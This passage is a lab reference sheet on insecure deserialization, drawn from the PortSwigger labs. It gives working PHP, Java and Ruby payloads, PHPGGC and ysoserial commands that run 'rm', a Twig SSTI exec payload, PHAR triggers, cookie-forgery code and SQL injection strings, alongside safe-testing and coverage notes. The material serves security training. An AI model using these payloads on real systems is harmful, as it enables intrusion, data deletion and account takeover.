  more likely to be guarded; less obviously dangerous ones such as
  `file_exists()` may not be. In Lab 10 the trigger is `file_exists()` on a
  controlled path attribute.
- Delivery: upload the PHAR via an image upload as a polyglot — a PHAR
  masquerading as a JPG — to pass file-type validation. The file extension
  is not checked when PHP reads a stream, so the image extension does not
  matter once the `phar://` path is used.
- Trigger shape: substitute the plain identifier with a `phar://` stream,
  e.g. `avatar=phar://wiener` in place of `avatar=wiener`.
- Gadget reachability: as long as the object class is supported by the
  site, both `__wakeup()` and `__destruct()` can fire through PHAR
  deserialization, so a PHAR can kick off a full gadget chain.
- Chain composition in the lab: PHAR metadata object → gadget chain
  (`Blog->desc`, `CustomTemplate->lockFilePath`) → Twig SSTI payload as the
  final sink. The deserialization lane delivers the payload; the template
  engine executes it.

### Gadget-chain concepts (all languages)

- Gadget: a snippet of existing application/library code that helps reach a
  goal; individually it may do nothing harmful with user input.
- Gadget chain: gadgets linked so each passes attacker-controlled data to
  the next, ending at a dangerous sink gadget where maximum damage occurs.
- The chain is not attacker-written code: all the code already exists on
  the site. The attacker controls only the data fed into the chain,
  typically via a magic method invoked during deserialization — the
  "kick-off gadget".
- Chains can be short (one or two steps) or long sequences of object
  instantiations and method invocations. In the wild, most insecure
  deserialization is exploitable only through gadget chains.
- Sources of chains, in order of effort: (1) pre-built chains from tools
  (ysoserial for Java, PHPGGC for PHP) — usable black-box because widely
  used libraries recur across sites; (2) documented chains found online and
  adapted manually (Ruby lane); (3) custom chains built from source by
  tracing kick-off gadget → invoked methods → sink, tracking controlled
  values and watching for secondary vulnerabilities.
- The vulnerability is deserializing user-controllable data, not the mere
  presence of a gadget chain. Removing one known chain does not fix the
  flaw — another chain, or a memory-corruption flaw reachable through
  deserialization, may remain. PortSwigger also notes publicly documented
  memory-corruption vulnerabilities exploitable via deserialization (e.g.
  through PHP's `unserialize()`) as a last-resort lane when gadget chains
  fail; deserialization entry points are rarely hardened against them
  because they were never meant to handle user input.
- Why chains are hard to foresee: modern sites pull in many libraries, each
  with dependencies, creating a large pool of classes and methods; an
  attacker can instantiate any of them and chain unexpected invocations
  from the source to an unrelated sink.

## Payloads — grouped functional payload strings/structures per language.

Lab payloads below use the labs' own destructive objective
(`rm /home/carlos/morale.txt`, deleting another user's account) because that
is what the official solutions state. On any real authorized target, replace
the command/file effect with a harmless proof (see Safe-testing notes) and
never delete another user's data.

### PHP — serialized objects

- Admin-flag flip (Lab 1):
  `O:4:"User":2:{s:8:"username";s:6:"wiener";s:5:"admin";b:1;}`
- Type-juggling auth bypass, PHP ≤ 7.x (Lab 2):
  `O:4:"User":2:{s:8:"username";s:13:"administrator";s:12:"access_token";i:0;}`
- Application-functionality path swap, attribute only (Lab 3):
  `s:11:"avatar_link";s:23:"/home/carlos/morale.txt"`
- Arbitrary object injection, destructor file delete (Lab 4):
  `O:14:"CustomTemplate":1:{s:14:"lock_file_path";s:23:"/home/carlos/morale.txt";}`
- Custom gadget chain, `__wakeup` → `__get` → `call_user_func(exec)` (Lab 9):
  `O:14:"CustomTemplate":2:{s:17:"default_desc_type";s:26:"rm /home/carlos/morale.txt";s:4:"desc";O:10:"DefaultMap":1:{s:8:"callback";s:4:"exec";}}`
- Theory-page example object (format reference):
  `O:4:"User":2:{s:4:"name";s:6:"carlos";s:10:"isLoggedIn";b:1;}`
- Theory-page privilege-check example:
  `O:4:"User":2:{s:8:"username";s:6:"carlos";s:7:"isAdmin";b:0;}` → flip `b:0` to `b:1`.

### PHP — tooling, signing, and PHAR

- PHPGGC Symfony chain (Lab 6):
  `./phpggc Symfony/RCE4 exec 'rm /home/carlos/morale.txt' | base64`
- Signed-cookie forgery (Lab 6; substitute the PHPGGC output and leaked key):
  `$cookie = urlencode('{"token":"' . $object . '","sig_hmac_sha1":"' . hash_hmac('sha1', $object, $secretKey) . '"}');`
- Twig SSTI sink payload delivered via deserialization (Lab 10):
  `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("rm /home/carlos/morale.txt")}}`
- PHAR object wiring (Lab 10):
  `$object = new CustomTemplate; $blog = new Blog; $blog->desc = '<Twig payload>'; $blog->user = 'user'; $object->template_file_path = $blog;`
- PHAR trigger (Lab 10):
  `GET /cgi-bin/avatar.php?avatar=phar://wiener`
- Source-disclosure probes: append `~` (`CustomTemplate.php~`, `.php~`
  backup extension); request referenced files (`/libs/CustomTemplate.php`,
  `/cgi-bin/libs/CustomTemplate.php`, `/cgi-bin/phpinfo.php`); browse
  indexes (`GET /cgi-bin`).

### Java — serialized streams and ysoserial

- Stream fingerprint: hex `ac ed`, Base64 prefix `rO0`.
- Exploit chain, Java ≤ 15 (Lab 5):
  `java -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64`
- Exploit chain, Java ≥ 16 (Lab 5):
  `java --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.trax=ALL-UNNAMED --add-opens=java.xml/com.sun.org.apache.xalan.internal.xsltc.runtime=ALL-UNNAMED --add-opens=java.base/java.net=ALL-UNNAMED --add-opens=java.base/java.util=ALL-UNNAMED -jar ysoserial-all.jar CommonsCollections4 'rm /home/carlos/morale.txt' | base64`
- Detection chains (ysoserial chain names; supply a Collaborator URL for
  `URLDNS`, a raw IP for `JRMPClient`): `URLDNS`, `JRMPClient`.
- Custom `readObject()` magic-method signature to look for in source:
  `private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException`
- SQL injection through a deserialized attribute (Lab 8):
  - Probe: `id` = `'`
  - Error-based extraction:
    `' UNION SELECT NULL, NULL, NULL, CAST(password AS numeric), NULL, NULL, NULL, NULL FROM users--`
  - Hackvertor decoded template (replace both `YOUR-PAYLOAD-HERE`):
    `<@base64>...sr#data.productcatalog.ProductTemplate...<@from_charcode><@get_len/></@from_charcode>YOUR-PAYLOAD-HERE<@set_len><@length>YOUR-PAYLOAD-HERE</@length></@set_len></@base64>`
- Source-disclosure probes: `/backup/AccessTokenUser.java`,
  `/backup/ProductTemplate.java`, `/backup` directory listing.

### Ruby — documented gadget adaptation

- No wire-format payload string is given on the fetched official pages. The
  official method is adaptation of the published chain:
  - Source: `Universal Deserialisation Gadget for Ruby 2.x-3.x` by `vakzz`
    on `devcraft.io` — copy its final payload-generation script.
  - Change the command in the script from `id` to the intended command.
  - Replace the script's final two lines with:
    `puts Base64.encode64(payload)`
  - Run the script; submit the Base64 output as the session cookie,
    URL-encoded.
- Session-cookie observation from the lab: the cookie holds a serialized
  ("marshaled") Ruby object.

## Impact notes — what a confirmed finding proves.

- Confirmed deserialization of attacker-controlled data proves the entry
  point to a greatly enlarged attack surface: the attacker can reuse
  existing application and library code in harmful ways. PortSwigger rates
  the impact as potentially very severe, often remote code execution.
- Even without code execution, confirmed findings in this class can
  demonstrate: privilege escalation (Lab 1: boolean flag flip to admin),
  authentication bypass (Lab 2: type juggling to another user's account),
  arbitrary file access/deletion through application functionality or a
  destructor (Labs 3, 4), and denial of service (listed on the topic page
  as a possible outcome).
- A gadget chain reaching a sink proves the full chain: kick-off magic
  method → intermediate gadgets → dangerous sink, with attacker-controlled
  data flowing end to end (Labs 5, 6, 7, 9). A signed-token bypass (Lab 6)
  additionally proves the integrity mechanism is defeated via key exposure,
  not merely absent.
- A PHAR finding (Lab 10) proves deserialization without any explicit
  `unserialize()` call — the upload + `phar://` file-operation path is
  itself the vulnerability, and the impact is whatever the delivered gadget
  chain reaches (code execution via SSTI in the lab).
- A secondary-vulnerability finding (Lab 8) proves deserialization as a
  delivery mechanism for another flaw class (SQL injection through a
  `readObject()` method), with data extraction as the demonstrated impact.
- Detection-gadget proof (URLDNS/JRMPClient) proves deserialization
  occurred on the server. It does not by itself prove code execution — it
  proves the entry point and justifies deeper chain work. State the two
  levels of proof separately in any finding.
- The vulnerability is the act of deserializing untrusted input. A finding
  stands even if a particular gadget chain is later removed: the entry
  point remains, and other chains or memory-corruption paths may exist.
  Conversely, the mere presence of a gadget-chain library without a
  deserialization entry point is not, on PortSwigger's framing, the
  vulnerability itself.

## Safe-testing notes — no destructive commands, test only on own/authorized objects, no file writes outside own test objects, prefer harmless proof (e.g. object-modification effects) over code execution.

- Only test systems you own or are explicitly authorized to test, within
  the authorized scope and rules. This file is reference material only and
  authorizes nothing.
- The lab payloads in this file delete another user's file/account because
  that is the labs' designed objective inside isolated, deliberately
  vulnerable targets. Never replay destructive lab objectives on a real
  target. Replace every destructive command with a harmless proof:
  - Prefer object-modification effects: flip a flag or value on your own
    session object and show the behaviour change (Lab 1 pattern), or point
    a path attribute at a file you own and control.
  - Prefer detection gadgets: `URLDNS` (DNS callback) or `JRMPClient`
    (TCP/timing) prove Java deserialization without executing commands.
  - Prefer benign commands if a chain must be demonstrated: a harmless,
    non-writing, non-deleting command whose effect is observable
    out-of-band (e.g. a DNS/HTTP callback to your own listener), never
    `rm`, never writes outside your own test objects, never shell access.
- Test only your own objects: your own account, your own session cookie,
  your own uploads, your own files. Never target another user's account,
  file, or data to prove a finding.
- No file writes outside your own test objects. Do not write shells,
  webshells, or persistent artefacts. Do not delete, overwrite, or modify
  files you do not own. For destructor/path gadgets, point the path at a
  throwaway file you created for the test.
- No destructive commands, no denial-of-service testing, no resource
  exhaustion. Deserialization payloads can be heavy and can crash parsers —
  keep payloads minimal, send one at a time, and stop at the first
  confirmation.
- Signed tokens: do not attempt to forge signatures on a real target unless
  key recovery is within the authorized scope and the proof uses your own
  token. A leaked signing key is itself a finding — report the leak; do not
  use a leaked production key to impersonate other users.
- PHAR testing: upload polyglots only to your own account's upload feature
  on an authorized target, trigger only your own uploaded file, and remove
  your test upload afterwards where the application allows.
- Source disclosure: reading backup files (`~`) and debug endpoints is
  part of the taught methodology, but only within authorized scope. Treat
  any secrets encountered (signing keys, credentials) as sensitive: do not
  record, reuse, or disclose them beyond what the authorized engagement
  requires, and report the disclosure itself.
- Stop conditions: stop at any step requiring another user's data, real
  credentials, payment, or destructive action. A detection-level proof
  (format identification + round-trip + harmless flip or DNS callback) is
  sufficient to report the entry point; deeper exploitation is optional
  and must stay within authorization.
- Memory-corruption lanes mentioned on the theory page are out of scope for
  safe web testing: do not run memory-corruption exploits against a live
  target to prove a deserialization finding.

## Coverage — labs enumerated (count), pages fetched, gaps (record load failures, do NOT invent content).

Labs enumerated: 10 of 10 expected labs verified against official pages.
No newer labs found: third-party complete counts dated August 2026 (10
labs) and October 2026 (10 of 10) agree with the 10 official lab pages
fetched; no 11th lab surfaced in any search. No removals found. One rename
noted: the brief's expected lab 10 name ("Exploiting PHAR deserialization
with a custom gadget chain") differs from the verified official title
("Using PHAR deserialization to deploy a custom gadget chain").

1. Modifying serialized objects — Apprentice — verified (see gap note on
   direct fetch).
2. Modifying serialized data types — Practitioner — page fetched.
3. Using application functionality to exploit insecure deserialization —
   Practitioner — page fetched (solution text; header/description block was
   absent from the text extraction).
4. Arbitrary object injection in PHP — Practitioner — page fetched.
5. Exploiting Java deserialization with Apache Commons — Practitioner —
   page fetched.
6. Exploiting PHP deserialization with a pre-built gadget chain —
   Practitioner — page fetched (solution text; header/description block was
   absent from the text extraction).
7. Exploiting Ruby deserialization using a documented gadget chain —
   Practitioner — page fetched.
8. Developing a custom gadget chain for Java deserialization — Expert —
   page fetched (solution text; header/description block was absent from
   the text extraction).
9. Developing a custom gadget chain for PHP deserialization — Expert —
   page fetched.
10. Using PHAR deserialization to deploy a custom gadget chain — Expert —
    page fetched (solution text; header/description block was absent from
    the text extraction).

Levels: the text extraction of several lab pages omits the level badge.
Levels above follow the official `PRACTITIONER` labels visible in search
results for Labs 2, 4, 5, and 7, the Apprentice attribution for Lab 1, and
the Practitioner (Labs 2–7) / Expert (Labs 8–10) groupings corroborated by
independent lab listings. No level was guessed for an individual lab
outside those groupings.

Pages fetched directly (11): the topic page, the exploiting page
(353 lines, read in full), and lab pages 2, 3, 4, 5, 6, 7, 8, 9, 10.

Gaps — load failures and content not present on fetched official pages
(nothing below was invented to fill them):

- Lab 1 direct fetch failed with a browser-service rate limit (HTTP 429)
  and was not retried. Lab 1's entry is distilled from the official page's
  indexed content returned in web search (full solution steps quoted from
  portswigger.net), consistent across independent mirrors. Treat Lab 1 as
  search-verified rather than directly fetched.
- The "View all deserialization labs" index page fetch also failed with
  HTTP 429 and was not retried. The 10-lab count is corroborated as
  described above, not taken from the index page itself.
- .NET deserialization: no content on any fetched official page. Not
  covered in this file.
- Python pickle: mentioned only as a terminology synonym ("pickling") on
  the topic page. No Python technique, payload, or lab content exists in
  the fetched material. Not covered beyond that mention.
- JSON type confusion / JSON auto-typing gadgets: no content on the
  fetched official pages. Only PHP loose-comparison type juggling is
  taught. Not covered beyond the PHP material.
- Ruby Marshal wire format (magic bytes, encoding details) and the
  internals of the Ruby gadget chain: not stated on the fetched official
  pages; the lab delegates to the documented exploit source. The Ruby
  sections record only what the official pages state.
- PHP magic methods beyond `__wakeup`, `__destruct`, `__get`, and
  `__construct`: not covered on the fetched official pages. Not presented
  as PortSwigger-taught.
- No account was created and no lab was run; lab levels, objectives, and
  steps are as published on the pages above, read 2026-11-14.
